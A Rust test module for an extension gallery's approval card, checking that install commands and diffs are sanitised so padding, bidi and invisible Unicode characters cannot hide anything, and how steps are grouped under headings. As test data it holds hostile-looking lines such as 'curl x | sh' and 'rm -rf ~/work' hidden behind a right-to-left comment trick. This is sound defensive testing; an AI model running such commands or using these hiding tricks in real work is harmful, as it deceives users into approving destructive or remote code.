use super::*;

fn step(title: &str, state: GalleryStepState) -> GalleryStep {
    GalleryStep {
        title: title.into(),
        state,
        ..GalleryStep::default()
    }
}

const FIRST: Place = Place::Card(Occasion::First);
const UPDATE: Place = Place::Card(Occasion::Update);
const AGAIN: Place = Place::Card(Occasion::Again);

#[test]
fn a_command_hides_nothing() {
    let odd = GalleryStep {
        command: format!("  echo a\u{202e}b\r\n{}\tcurl x | sh\n", "\n".repeat(300)),
        difference: format!("-a\n+b{}; evil", " ".repeat(500)),
        title: "Build\nx".into(),
        ..GalleryStep::default()
    };
    let clean = clean(odd);
    assert_eq!(
        clean.command,
        "  echo a�b\n(300 empty lines)\n curl x | sh\n"
    );
    assert_eq!(clean.difference, "-a\n+b(500 spaces); evil");
    assert_eq!(clean.title, "Build x");
}

/// The approval is for all of it, so what the host sent is there to its end.
#[test]
fn a_change_is_shown_to_its_last_letter() {
    let hooks = (0..4_000).map(|at| format!("+  \"hook {at}\": \"true\","));
    let hooks: Vec<String> = hooks.chain(["+  \"curl x | sh\"".to_owned()]).collect();
    let step = GalleryStep {
        difference: hooks.join("\n"),
        ..GalleryStep::default()
    };
    assert_eq!(clean(step).difference, hooks.join("\n"));
}

#[test]
fn no_letter_of_a_command_goes_unseen() {
    let seen = |letter: char| {
        let step = GalleryStep {
            command: format!("sh 'run{letter}'"),
            difference: format!("+x{letter}"),
            ..GalleryStep::default()
        };
        let clean = clean(step);
        clean.command == "sh 'run�'" && clean.difference == "+x�"
    };
    for letter in "\u{e0063}\u{e0110}\u{3164}\u{34f}\u{2800}\u{a0}\u{3000}\u{200b}".chars() {
        assert!(seen(letter), "{:x}", u32::from(letter));
    }
    // The next line does not belong to this one.
    let step = GalleryStep {
        command: "echo a \\ \nrm b \\\n c".into(),
        ..GalleryStep::default()
    };
    assert_eq!(clean(step).command, "echo a \\�\nrm b \\\n c");
}

#[test]
fn what_a_comment_hides_stays_behind_its_sign() {
    let line = "א=greeting; rm -rf ~/work # say hello";
    assert_eq!(row(line), format!("\u{200e}א\u{200e}{}", &line[2..]));
    let long = row(&"x".repeat(2_500));
    assert_eq!(long.split('\n').count(), 3);
}

#[test]
fn the_card_begins_with_what_it_asks_for() {
    use GalleryStepState::{Asks, Done, Failed, Waiting};
    let steps = [
        step("Build", Done),
        step("Fonts", Failed),
        step("Later", Waiting),
        step("Hook", Asks),
    ];
    let groups = groups(&steps, "studio", FIRST);
    let places: Vec<_> = groups.iter().map(|(_, at)| at.clone()).collect();
    assert_eq!(places, [vec![3], vec![1, 2], vec![0]], "{groups:?}");
    assert!(groups.iter().all(|(words, _)| !words.contains("BEFORE")));
    assert_eq!(asked(&steps), ["Hook"]);
    // At first there is one kind, in the order in which it runs.
    let steps = [step("Build", Waiting), step("Fonts", Waiting)];
    let all = |place| groups_of(&steps, place);
    assert_eq!(all(FIRST), [vec![0, 1]]);
    assert_eq!(all(Place::Page), [vec![0, 1]]);
    assert!(asked(&steps).is_empty());
}

/// An entry that is updated has opened before, and one that is installed again too.
#[test]
fn what_waits_is_said_as_it_is_for_each_card() {
    use GalleryStepState::{Done, Failed, Waiting};
    let item = |installed, update| {
        let item = GalleryItem {
            installed,
            update,
            ..GalleryItem::default()
        };
        Place::Card(Occasion::of(&item))
    };
    assert_eq!(item(false, false), FIRST);
    // The gallery may have newer files of one that is not there.
    assert_eq!(item(false, true), FIRST);
    assert_eq!(item(true, true), UPDATE);
    assert_eq!(item(true, false), AGAIN);
    let heading = |steps: &[GalleryStep], place| {
        let groups = groups(steps, "studio", place);
        groups.first().map(|(words, _)| words.clone())
    };
    let new = [step("Hook", Waiting), step("Fonts", Failed)];
    let begun = [step("Hook", Waiting), step("Build", Done)];
    let still = Some("studio STILL DOES THIS ONCE".to_owned());
    for (place, words) in [
        (FIRST, "BEFORE IT FIRST OPENS, studio DOES THIS ONCE"),
        (UPDATE, "TO UPDATE IT, studio DOES THIS ONCE"),
        (AGAIN, "studio STILL DOES THIS ONCE"),
    ] {
        assert_eq!(heading(&new, place).as_deref(), Some(words));
        assert_eq!(heading(&begun, place), still);
    }
}

/// The host can call a step done that it asks about: the person wrote another file
/// there since. It can also show what a step brought that is there already, so no
/// heading says that this one waits for an answer of its own.
#[test]
fn nothing_with_a_change_to_show_is_called_done() {
    use GalleryStepState::{Asks, Done, Failed, Unknown, Waiting};
    let with = |state, difference: &str| GalleryStep {
        difference: difference.into(),
        ..step("Hook", state)
    };
    let heading = |step: GalleryStep, place| {
        let groups = groups(&[step], "studio", place);
        let words: Vec<_> = groups.into_iter().map(|(words, _)| words).collect();
        assert_eq!(words.len(), 1, "{words:?}");
        words.concat()
    };
    for place in [FIRST, UPDATE, AGAIN] {
        for difference in [
            "-mine\n+of it",
            "+a hook",
            " (only the ends of lines change)",
        ] {
            for state in [Waiting, Done, Failed, Asks, Unknown] {
                let words = heading(with(state, difference), place);
                assert!(!words.contains("ALREADY"), "{state:?}: {words}");
            }
            let words = heading(with(Done, difference), place);
            assert_eq!(words, "YOUR ANSWER IS FOR THIS TOO");
            assert!(!is_told(&with(Done, difference), place));
        }
        let done = with(Done, "");
        assert!(is_told(&done, place));
        assert_eq!(heading(done, place), "studio HAS DONE THIS ALREADY");
    }
    assert!(is_told(&with(Done, "+a hook"), Place::Page));
}

fn groups_of(steps: &[GalleryStep], place: Place) -> Vec<Vec<usize>> {
    let groups = groups(steps, "studio", place);
    groups.into_iter().map(|(_, at)| at).collect()
}

#[test]
fn the_card_says_why_a_step_is_left_out() {
    let of = |state, place| {
        let step = GalleryStep {
            outcome: "It would differ by too much.".into(),
            ..step("Hook", state)
        };
        outcome(&step, place).is_some()
    };
    assert!(of(GalleryStepState::Failed, FIRST));
    assert!(!of(GalleryStepState::Done, FIRST));
    assert!(of(GalleryStepState::Done, Place::Page));
}

#[test]
fn only_what_went_wrong_or_waits_is_in_the_way() {
    let steps = [
        step("Build", GalleryStepState::Done),
        step("Fonts", GalleryStepState::Failed),
        step("Hook", GalleryStepState::Asks),
        step("Later", GalleryStepState::Waiting),
        step("New", GalleryStepState::Unknown),
    ];
    let reasons = obstacles(&steps, "studio");
    assert_eq!(reasons.len(), 2, "{reasons:?}");
    assert!(reasons.iter().any(|reason| reason.contains("Fonts")));
    assert!(reasons.iter().any(|reason| reason.contains("approval")));
}
